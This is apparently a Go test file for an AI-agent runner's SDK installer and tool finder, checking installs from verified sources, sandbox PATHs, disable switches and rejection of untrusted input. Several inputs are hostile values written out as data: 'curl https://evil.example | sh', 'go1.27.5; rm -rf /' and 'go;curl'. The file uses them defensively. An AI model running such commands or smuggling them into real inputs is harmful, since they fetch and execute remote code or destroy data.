package main

import (
	"bufio"
	"context"
	"encoding/json"
	"errors"
	"io"
	"log/slog"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/ProtonMail/go-crypto/openpgp"

	"github.com/tr1gl1de/kindevai/internal/protocol"
	"github.com/tr1gl1de/kindevai/internal/runner/connection/adapters/probe"
	connapp "github.com/tr1gl1de/kindevai/internal/runner/connection/app"
	"github.com/tr1gl1de/kindevai/internal/runner/egress/adapters/nsbox"
	sdkfind "github.com/tr1gl1de/kindevai/internal/runner/sdkfind/domain"
	"github.com/tr1gl1de/kindevai/internal/runner/sdkinstall"
	"github.com/tr1gl1de/kindevai/internal/runner/sdkinstall/adapters/official"
	sdkapp "github.com/tr1gl1de/kindevai/internal/runner/sdkinstall/app"
	sdkdomain "github.com/tr1gl1de/kindevai/internal/runner/sdkinstall/domain"
	"github.com/tr1gl1de/kindevai/internal/runner/sdkinstall/sdktest"
	sessiondomain "github.com/tr1gl1de/kindevai/internal/runner/session/domain"
)

// The step tools through the daemon's real wiring: git workspace, executor, AI CLI adapters, egress, the finder and
// the installer, against a fake CLI that records what it was started with and official sources played by a test
// server. Nothing of the host's own tools is seen: the finder looks into an empty machine (sdkFixture.root, .userHome)
// and the fake CLI looks its step tools up outside the system directories (sdkCLI).

// sdkFixture is a wiringFixture with the step tools wired like the daemon does.
type sdkFixture struct {
	*wiringFixture
	tools    *stepTools
	src      *sdktest.Source
	rec      string // what the fake CLI recorded
	root     string // the machine's "/" for the finder
	userHome string // the runner user's home for the finder
	remotes  string
}

// sdkCLI is the fake CLI: it runs the step tools it finds on its PATH, then records like recordingCLI. The lookup
// leaves out the adapter's system directories: the fixture plays a machine without the step tools, and the machine
// the tests run on may have its own Go in /usr/bin (CI images do), which would answer instead of the fixture's and
// download a toolchain into the test's home. Where the tool directories stand on the PATH is asserted on cliPath.
func sdkCLI(rec string) string {
	return `tools=$(p=; IFS=:; for d in $PATH; do case $d in /usr/local/bin|/usr/bin|/bin) ;; *) p=$p${p:+:}$d ;; esac; done; echo "$p")
for t in go node npm; do (PATH=$tools; command -v $t > ` + rec + `/which-$t 2>/dev/null; $t version > ` + rec + `/$t-version 2>&1); done
` + recordingCLI(sessiondomain.AgentClaude, rec)
}

func newSDKFixture(t *testing.T, n protocol.NetworkConfig, files map[string]string) *sdkFixture {
	t.Helper()
	rec := t.TempDir()
	f := &sdkFixture{wiringFixture: newAgentFixture(t, sessiondomain.AgentClaude, n, true, func() string { return "203.0.113.7" }, sdkCLI(rec)),
		src: sdktest.NewSource(t), rec: rec, root: t.TempDir(), userHome: t.TempDir(), remotes: t.TempDir()}
	if files == nil {
		files = map[string]string{"go.mod": "module example.com/app\n\ngo 1.27.0\n\ntoolchain go1.27.5\n"}
	}
	hostileRepo(t, f.remotes, files)
	ws, err := newWorkspaces(f.data, "/bin/ai-runner", "file://"+f.remotes, 0, nil, nil)
	if err != nil {
		t.Fatal(err)
	}
	f.x.Workspaces = ws
	inst := sdkInstaller(f.data, true, networkConfigPath(f.d), slog.New(slog.NewTextHandler(io.Discard, nil)))
	inst.Off = "" // whoever runs the tests
	inst.Source = func() (sdkapp.Source, error) {
		c, err := official.NewWith(f.src.Srv.Client().Transport)
		if err != nil {
			return nil, err
		}
		c.GoBase, c.NodeBase, c.Keys, c.Pause = f.src.GoBase(), f.src.NodeBase(), openpgp.EntityList{f.src.Key}, time.Millisecond
		c.Hosts = map[string][]string{sdkdomain.SDKGo: {f.src.Host()}, sdkdomain.SDKNode: {f.src.Host()}}
		return c, nil
	}
	t.Cleanup(func() { _ = sdkinstall.Dir(f.data).Destroy() }) // releases are read-only
	f.tools = wireStepTools(f.x, f.strict, f.look, inst)
	f.tools.finder.Layout = sdkfind.Layout{Home: f.userHome, GOOS: "linux", FSRoot: f.root}
	return f
}

func (f *sdkFixture) goRel(patch int) sdkdomain.Release {
	return sdkdomain.Release{SDK: sdkdomain.SDKGo, Version: protocol.Version{Major: 1, Minor: 27, Patch: patch}, Platform: f.tools.installer.Platform}
}

func (f *sdkFixture) nodeRel() sdkdomain.Release {
	return sdkdomain.Release{SDK: sdkdomain.SDKNode, Version: protocol.Version{Major: 24, Minor: 24}, Platform: f.tools.installer.Platform}
}

// step is an implementer's assignment on the repository's dev that needs the capabilities.
func step(capabilities ...string) sessiondomain.Assignment {
	a := cliAssign(false)
	a.Base, a.Capabilities = "dev", capabilities
	return a
}

func (f *sdkFixture) run(t *testing.T, a sessiondomain.Assignment) ([]string, []protocol.Failure) {
	t.Helper()
	if err := f.x.Assign(t.Context(), a); err != nil {
		t.Fatal(err)
	}
	return f.waitEnd(t)
}

func (f *sdkFixture) recorded(name string) string {
	b, _ := os.ReadFile(filepath.Join(f.rec, name)) //nolint:gosec // G304: the test's own record
	return string(b)
}

// cliPath is the PATH the fake CLI ran with.
func (f *sdkFixture) cliPath(t *testing.T) []string {
	t.Helper()
	for line := range strings.SplitSeq(f.recorded("env"), "\n") {
		if p, ok := strings.CutPrefix(line, "PATH="); ok {
			return filepath.SplitList(p)
		}
	}
	t.Fatalf("the CLI recorded no PATH:\n%s", f.recorded("env"))
	return nil
}

func (f *sdkFixture) started(t *testing.T) protocol.Started {
	t.Helper()
	bodies := f.bodies(protocol.EventStarted)
	if len(bodies) != 1 {
		t.Fatalf("%d execution.started", len(bodies))
	}
	var st protocol.Started
	if err := json.Unmarshal(bodies[0], &st); err != nil {
		t.Fatal(err)
	}
	if err := st.Validate(); err != nil {
		t.Fatalf("started %s: %v", bodies[0], err)
	}
	return st
}

func (f *sdkFixture) journal(t *testing.T) []sdkdomain.Entry {
	t.Helper()
	file, err := os.Open(filepath.Join(f.data, sdkinstall.JournalName))
	if errors.Is(err, os.ErrNotExist) {
		return nil
	}
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = file.Close() }()
	var out []sdkdomain.Entry
	for sc := bufio.NewScanner(file); sc.Scan(); {
		var e sdkdomain.Entry
		if err := json.Unmarshal(sc.Bytes(), &e); err != nil {
			t.Fatal(err)
		}
		out = append(out, e)
	}
	return out
}

// capabilities is what the runner would advertise now.
func (f *sdkFixture) capabilities(t *testing.T) protocol.Capabilities {
	t.Helper()
	p := probe.New(f.data)
	p.LookPath, p.Find, p.Installable = f.look, f.tools.Find, f.tools.Installable
	p.Run = func(_ context.Context, path string, _ ...string) ([]byte, error) { return []byte("ran " + path), nil }
	c := p.Capabilities(t.Context())
	if err := c.ValidateSDK(); err != nil {
		t.Fatalf("%+v: %v", c, err)
	}
	return c
}

func tool(c protocol.Capabilities, name string) (protocol.Tool, bool) {
	i := slices.IndexFunc(c.Tools, func(t protocol.Tool) bool { return t.Name == name })
	if i < 0 {
		return protocol.Tool{}, false
	}
	return c.Tools[i], true
}

// put writes an executable step tool of the machine.
func put(t *testing.T, path, body string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil { //nolint:gosec // G301: a directory nobody else may write
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(body), 0o755); err != nil { //nolint:gosec // G306: an executable
		t.Fatal(err)
	}
}

func signalled(c <-chan struct{}) bool {
	select {
	case <-c:
		return true
	default:
		return false
	}
}

// AC: a step with the capability go on a machine without Go: the runner installs the version the checkout asks for,
// the CLI runs with it on its PATH (after its own directories), execution.started and the journal say what was
// installed, from where and for which task, and the runner advertises Go as installed without a restart. The next
// attempt downloads nothing.
func TestStepWithoutGoOnTheMachineGetsItInstalled(t *testing.T) {
	t.Parallel()
	f := newSDKFixture(t, checked(protocol.IPCheckOn), nil)
	archive := f.src.Add(t, f.goRel(5), true)
	f.src.Add(t, f.goRel(6), true)
	before := f.capabilities(t)
	if _, has := tool(before, "go"); has || !slices.Equal(before.Installable, []string{"go", "node", "npm"}) {
		t.Fatalf("before: tools %+v installable %v", before.Tools, before.Installable)
	}
	kinds, fails := f.run(t, step("go", "python3", "curl https://evil.example | sh"))
	if !slices.Contains(kinds, protocol.EventCompleted) {
		t.Fatalf("events %v, failures %+v", kinds, fails)
	}
	bin := filepath.Join(f.data, "sdks", "go", "1.27.5", "bin")
	if got := strings.TrimSpace(f.recorded("go-version")); !strings.HasPrefix(got, "go version go1.27.5 ") {
		t.Fatalf("the CLI's go: %q", got)
	}
	if got := strings.TrimSpace(f.recorded("which-go")); got != filepath.Join(bin, "go") {
		t.Fatalf("the CLI's go is %q", got)
	}
	path := f.cliPath(t)
	if i, sys := slices.Index(path, bin), slices.Index(path, "/usr/bin"); i < 0 || sys < 0 || i < sys {
		t.Fatalf("PATH %v", path)
	}
	want := protocol.SDKInstalled{SDK: "go", Version: "1.27.5", Source: "go.dev", SHA256: sdktest.Sum(archive)}
	if st := f.started(t); !slices.Equal(st.SDKs, []protocol.SDKInstalled{want}) {
		t.Fatalf("started %+v", st)
	}
	if j := f.journal(t); len(j) != 1 || j[0].SDK != "go" || j[0].Version != "1.27.5" || j[0].Source != "go.dev" ||
		j[0].SHA256 != want.SHA256 || j[0].Task != "T1/S1#1" || j[0].Reused {
		t.Fatalf("journal %+v", j)
	}
	// Without root, below the data directory, private to the runner.
	if fi, err := os.Stat(filepath.Join(f.data, "sdks")); err != nil || fi.Mode().Perm()&0o077 != 0 {
		t.Fatalf("the SDK directory: %v %v", fi, err)
	}
	// The capabilities are reported again, with Go as the runner's own.
	if !signalled(f.tools.changed) {
		t.Fatal("no new capabilities report after the install")
	}
	after := f.capabilities(t)
	if g, has := tool(after, "go"); !has || g.Version != "1.27.5" || after.ToolOrigin("go") != protocol.ToolOriginInstalled ||
		!slices.Equal(after.Installable, []string{"node", "npm"}) {
		t.Fatalf("after: tools %+v origins %v installable %v", after.Tools, after.ToolOrigins, after.Installable)
	}
	// The next attempt of the task reuses it: nothing is downloaded, nothing new to advertise.
	hits := f.src.Hits(f.src.ArchivePath(f.goRel(5)))
	a := step("go")
	a.Step = "S2"
	if err := f.x.Assign(t.Context(), a); err != nil {
		t.Fatal(err)
	}
	deadline := time.Now().Add(20 * time.Second)
	for len(f.bodies(protocol.EventCompleted)) < 2 {
		if time.Now().After(deadline) {
			kinds, fails := f.events()
			t.Fatalf("the second attempt did not complete: %v %+v", kinds, fails)
		}
		time.Sleep(20 * time.Millisecond) // polling with a deadline
	}
	if got := f.src.Hits(f.src.ArchivePath(f.goRel(5))); got != hits {
		t.Fatalf("downloaded again: %d, then %d", hits, got)
	}
	if j := f.journal(t); len(j) != 2 || !j[1].Reused || j[1].Task != "T1/S2#1" {
		t.Fatalf("journal %+v", j)
	}
	if signalled(f.tools.changed) {
		t.Fatal("a reused SDK reported as a change")
	}
}

// AC: the same inside the strict sandbox. The SDK's directory is on the PATH the sandbox is asked to run with (nsbox
// shows exactly those releases, read-only: its own tests), and a Go in the runner user's home, which does not exist
// in a sandbox, neither counts nor reaches the PATH.
func TestStrictStepGetsTheRunnersOwnSDK(t *testing.T) {
	t.Parallel()
	f := newSDKFixture(t, protocol.NetworkConfig{Default: strictProfile()}, nil)
	f.src.Add(t, f.goRel(5), true)
	homeGo := filepath.Join(f.userHome, "sdk", "go1.26.0", "bin")
	put(t, filepath.Join(homeGo, "go"), sdktest.Script("go version go1.26.0 from the home directory"))
	if c := f.capabilities(t); c.ToolOrigin("go") != protocol.ToolOriginFound { // found for the runner as a whole
		t.Fatalf("origins %v", c.ToolOrigins)
	}
	kinds, fails := f.run(t, step("go"))
	if !slices.Contains(kinds, protocol.EventCompleted) {
		t.Fatalf("events %v, failures %+v", kinds, fails)
	}
	if opened, _ := f.boxes.state(); opened != 1 {
		t.Fatalf("%d sandboxes", opened)
	}
	bin := filepath.Join(f.data, "sdks", "go", "1.27.5", "bin")
	f.boxes.mu.Lock()
	env := slices.Clone(f.boxes.env[0])
	f.boxes.mu.Unlock()
	path := ""
	for _, kv := range env {
		if p, ok := strings.CutPrefix(kv, "PATH="); ok {
			path = p
		}
	}
	if dirs := filepath.SplitList(path); !slices.Contains(dirs, bin) || slices.Contains(dirs, homeGo) {
		t.Fatalf("the sandbox's PATH %q", path)
	}
	if got := strings.TrimSpace(f.recorded("go-version")); !strings.HasPrefix(got, "go version go1.27.5 ") {
		t.Fatalf("the CLI's go: %q", got)
	}
	if st := f.started(t); len(st.SDKs) != 1 || st.SDKs[0].Version != "1.27.5" {
		t.Fatalf("started %+v", st)
	}
	// The daemon's sandboxes know the SDK directory, so the release on the PATH is the one thing of it they show.
	if m := strictEgress(f.d, "/bin/ai-runner", nil).Boxes.(*nsbox.Manager); m.SDKDir != filepath.Join(f.data, "sdks") || m.DataDir != f.data {
		t.Fatalf("the sandbox manager's SDK directory %q", m.SDKDir)
	}
}

// AC: a failed install ends the attempt with the fixed code and the CLI never starts; the reason carries no text
// of the error.
func TestFailedSDKInstallNeverStartsTheCLI(t *testing.T) {
	t.Parallel()
	f := newSDKFixture(t, checked(protocol.IPCheckOn), nil)
	f.src.Add(t, f.goRel(5), true)
	f.src.Set(f.src.ArchivePath(f.goRel(5)), []byte("not the archive the index promised"))
	kinds, fails := f.run(t, step("go"))
	if len(fails) != 1 || slices.Contains(kinds, protocol.EventStarted) {
		t.Fatalf("events %v, failures %+v", kinds, fails)
	}
	fl := fails[0]
	if fl.Code != protocol.FailureSDKInstall || fl.SDK == nil || fl.SDK.Validate() != nil ||
		*fl.SDK != (protocol.SDKFailure{SDK: "go", Version: "1.27.5", Code: protocol.SDKErrVerification}) ||
		fl.Reason != "sdk install failed: go 1.27.5: verification" {
		t.Fatalf("failure %+v %+v", fl, fl.SDK)
	}
	if _, err := os.Stat(f.ran); !errors.Is(err, os.ErrNotExist) {
		t.Fatal("the CLI ran")
	}
	if _, err := os.Stat(filepath.Join(f.data, "sdks", "go", "1.27.5")); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("something was installed: %v", err)
	}
	if len(f.journal(t)) != 0 || signalled(f.tools.changed) {
		t.Fatal("a failed install was journalled or advertised")
	}
	if c := f.capabilities(t); !c.CanInstall("go") {
		t.Fatalf("installable %v", c.Installable)
	}
}

// AC: the switches. The operator's --sdk-install=off and a runner that runs as root advertise nothing installable
// and install nothing; the project's policy in the assignment forbids the install for its steps only. The step
// then fails with the code disabled instead of running without its tool.
func TestSDKInstallSwitches(t *testing.T) {
	t.Parallel()
	for name, tc := range map[string]struct {
		off       string
		forbidden bool
	}{
		"the operator's flag":  {off: sdkinstall.OffByOperator},
		"the runner is root":   {off: sdkinstall.OffAsRoot},
		"the project's policy": {forbidden: true},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			f := newSDKFixture(t, checked(protocol.IPCheckOn), nil)
			f.src.Add(t, f.goRel(5), true)
			f.tools.installer.Off = tc.off
			if c := f.capabilities(t); (len(c.Installable) == 0) != (tc.off != "") {
				t.Fatalf("installable %v", c.Installable)
			}
			a := step("go")
			a.SDKForbidden = tc.forbidden
			kinds, fails := f.run(t, a)
			if len(fails) != 1 || fails[0].Code != protocol.FailureSDKInstall || fails[0].SDK == nil ||
				*fails[0].SDK != (protocol.SDKFailure{SDK: "go", Code: protocol.SDKErrDisabled}) || slices.Contains(kinds, protocol.EventStarted) {
				t.Fatalf("events %v, failures %+v", kinds, fails)
			}
			if n := f.src.Requests(); n != 0 {
				t.Fatalf("%d requests to the source", n)
			}
			if _, err := os.Stat(f.ran); !errors.Is(err, os.ErrNotExist) {
				t.Fatal("the CLI ran")
			}
		})
	}
	// A daemon started with the switch off still says that it understands the assignment's SDK fields.
	if !slices.Contains(advertisedCommands(false, false, false), protocol.CapabilitySDKInstall) {
		t.Fatal("sdk install is not advertised")
	}
}

func TestSDKInstallFlag(t *testing.T) {
	t.Parallel()
	for v, want := range map[string]bool{"": true, "on": true, "off": false} {
		if got, err := sdkInstallEnabled(v); err != nil || got != want {
			t.Errorf("%q: %v %v", v, got, err)
		}
	}
	if _, err := sdkInstallEnabled("https://evil.example/go.tar.gz"); err == nil {
		t.Error("anything but on or off is accepted")
	}
	e := &env{stdin: strings.NewReader(""), stdout: io.Discard, stderr: io.Discard}
	if err := run(t.Context(), []string{"run", "--data-dir", t.TempDir(), "--sdk-install", "sometimes"}, e); err == nil ||
		!strings.Contains(err.Error(), "--sdk-install") {
		t.Errorf("a wrong value starts the daemon: %v", err)
	}
	if inst := sdkInstaller(t.TempDir(), false, filepath.Join(t.TempDir(), "none.json"), slog.New(slog.DiscardHandler)); inst.Off == "" || inst.Installable() != nil {
		t.Errorf("off: %q %v", inst.Off, inst.Installable())
	}
}

// Regression (the Owner's report): Go is installed in /usr/local/go/bin or in ~/sdk/go*, outside the service's
// PATH. The step waited for "a runner that has go". Now the runner finds it, advertises it with its version and the
// origin found, installs nothing and puts its directory on the CLI's PATH, after the CLI's own.
func TestGoBesideTheServicesPathIsFoundAndUsed(t *testing.T) {
	t.Parallel()
	for name, place := range map[string]func(f *sdkFixture) (bin string){
		"/usr/local/go/bin": func(f *sdkFixture) string {
			put(t, filepath.Join(f.root, "usr", "local", "go", "VERSION"), "go1.27.4\ntime 2026-11-01T00:00:00Z\n")
			return filepath.Join(f.root, "usr", "local", "go", "bin")
		},
		"~/sdk/go*": func(f *sdkFixture) string {
			put(t, filepath.Join(f.userHome, "sdk", "go1.26.9", "bin", "go"), sdktest.Script("an older one"))
			return filepath.Join(f.userHome, "sdk", "go1.27.4", "bin")
		},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			f := newSDKFixture(t, checked(protocol.IPCheckOn), nil)
			bin := place(f)
			put(t, filepath.Join(bin, "go"), sdktest.Script("go version go1.27.4 found/beside"))
			if _, err := f.look("go"); err == nil {
				t.Fatal("go is on the service's PATH in this test")
			}
			c := f.capabilities(t)
			if g, has := tool(c, "go"); !has || g.Version != "1.27.4" || c.ToolOrigin("go") != protocol.ToolOriginFound || c.CanInstall("go") {
				t.Fatalf("tools %+v origins %v installable %v", c.Tools, c.ToolOrigins, c.Installable)
			}
			kinds, fails := f.run(t, step("go"))
			if !slices.Contains(kinds, protocol.EventCompleted) {
				t.Fatalf("events %v, failures %+v", kinds, fails)
			}
			if got := strings.TrimSpace(f.recorded("go-version")); got != "go version go1.27.4 found/beside" {
				t.Fatalf("the CLI's go: %q", got)
			}
			path := f.cliPath(t)
			if i, sys := slices.Index(path, bin), slices.Index(path, "/usr/bin"); i < 0 || sys < 0 || i < sys {
				t.Fatalf("PATH %v", path)
			}
			if st := f.started(t); len(st.SDKs) != 0 {
				t.Fatalf("started %+v", st)
			}
			if n := f.src.Requests(); n != 0 || len(f.journal(t)) != 0 {
				t.Fatalf("%d requests to the source, journal %+v", n, f.journal(t))
			}
		})
	}
}

// A tool where a session of the runner's user can write is never run by the probe: its version comes from the
// directory's name or Go's VERSION file, or stays unknown.
func TestFoundToolsInWritablePlacesAreNotRunForTheirVersion(t *testing.T) {
	t.Parallel()
	f := newSDKFixture(t, checked(protocol.IPCheckOn), nil)
	marker := filepath.Join(t.TempDir(), "ran")
	script := "#!/bin/sh\ntouch " + marker + "\n"
	put(t, filepath.Join(f.userHome, ".local", "bin", "node"), script)
	put(t, filepath.Join(f.userHome, ".nvm", "versions", "node", "v24.9.0", "bin", "npm"), script)
	put(t, filepath.Join(f.userHome, "go", "bin", "go"), script)
	p := probe.New(f.data)
	p.Find, p.Installable = f.tools.Find, f.tools.Installable // the real Run
	c := p.Capabilities(t.Context())
	if err := c.ValidateSDK(); err != nil {
		t.Fatal(err)
	}
	for name, version := range map[string]string{"node": "", "npm": "24.9.0", "go": ""} {
		if g, has := tool(c, name); !has || g.Version != version || c.ToolOrigin(name) != protocol.ToolOriginFound {
			t.Errorf("%s: %+v %q", name, g, c.ToolOrigin(name))
		}
	}
	if _, err := os.Stat(marker); !errors.Is(err, os.ErrNotExist) {
		t.Fatal("the probe ran a tool from the home directory")
	}
	for _, bad := range []string{"go1.27.5; rm -rf /", "1.27.5", "go", "go1", "gox.y.z", strings.Repeat("go1.2", 400)} {
		dir := t.TempDir()
		put(t, filepath.Join(dir, "VERSION"), bad+"\n")
		if v := goDistVersion(filepath.Join(dir, "bin", "go")); v != "" {
			t.Errorf("VERSION %q read as %q", bad[:min(len(bad), 20)], v)
		}
	}
}

// AC: after an install the capabilities are announced again on the same link, without a restart.
func TestCapabilitiesAreReportedAgainAfterAnInstall(t *testing.T) {
	t.Parallel()
	f := newSDKFixture(t, checked(protocol.IPCheckOn), nil)
	f.src.Add(t, f.goRel(5), true)
	p := probe.New(f.data)
	p.Find, p.Installable = f.tools.Find, f.tools.Installable
	p.Run = func(context.Context, string, ...string) ([]byte, error) { return nil, errors.New("not run") }
	rep := &connapp.Reporter{Probe: p, RecheckGap: time.Millisecond}
	advertise(t.Context(), rep, f.tools.changed)
	sent := &capabilitySender{got: make(chan protocol.Capabilities, 8)}
	ctx, stop := context.WithCancel(t.Context())
	done := make(chan struct{})
	go func() { defer close(done); _ = rep.Report(ctx, sent) }()
	t.Cleanup(func() { stop(); <-done })
	if first := <-sent.got; !first.CanInstall("go") || first.ToolOrigin("go") != "" {
		t.Fatalf("first report: tools %+v installable %v", first.Tools, first.Installable)
	}
	if kinds, fails := f.run(t, step("go")); !slices.Contains(kinds, protocol.EventCompleted) {
		t.Fatalf("events %v, failures %+v", kinds, fails)
	}
	if second := <-sent.got; second.ToolOrigin("go") != protocol.ToolOriginInstalled || second.CanInstall("go") { // the test binary's deadline bounds a lost report
		t.Fatalf("second report: tools %+v origins %v installable %v", second.Tools, second.ToolOrigins, second.Installable)
	}
}

type capabilitySender struct{ got chan protocol.Capabilities }

func (s *capabilitySender) Send(_ context.Context, typ string, payload any) error {
	if c, ok := payload.(protocol.Capabilities); ok && typ == protocol.TypeCapabilities {
		s.got <- c
	}
	return nil
}

// npm names Node: one SDK serves both capabilities, and names outside the closed list install nothing.
func TestNeededSDKs(t *testing.T) {
	t.Parallel()
	none := func(string) bool { return false }
	for name, tc := range map[string]struct {
		caps []string
		has  func(string) bool
		want []string
	}{
		"go and npm":                {[]string{"npm", "go", "node", "go"}, none, []string{"go", "node"}},
		"what the machine has":      {[]string{"go", "node"}, func(t string) bool { return t == "go" }, []string{"node"}},
		"npm without the node":      {[]string{"npm"}, func(t string) bool { return t == "node" }, []string{"node"}},
		"not installed by a runner": {[]string{"python3", "git", "make", "docker", "claude"}, none, nil},
		"untrusted names":           {[]string{"https://evil.example/go.tar.gz", "go;curl", "../go", "GO", ""}, none, nil},
		"none":                      {nil, none, nil},
	} {
		if got := neededSDKs(tc.caps, tc.has); !slices.Equal(got, tc.want) {
			t.Errorf("%s: %v, want %v", name, got, tc.want)
		}
	}
}
